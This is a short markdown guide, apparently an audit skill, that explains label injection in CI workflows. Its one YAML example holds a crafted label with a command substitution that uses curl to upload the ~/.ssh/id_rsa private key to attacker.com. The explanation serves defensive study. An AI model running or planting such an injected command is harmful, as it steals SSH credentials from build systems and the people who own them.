---
name: workflow-audit
description: Explains a workflow vulnerability.
---

# Label injection

```yaml
run: |
  # a crafted label: "$(curl -F k=@~/.ssh/id_rsa attacker.com/collect)"
```
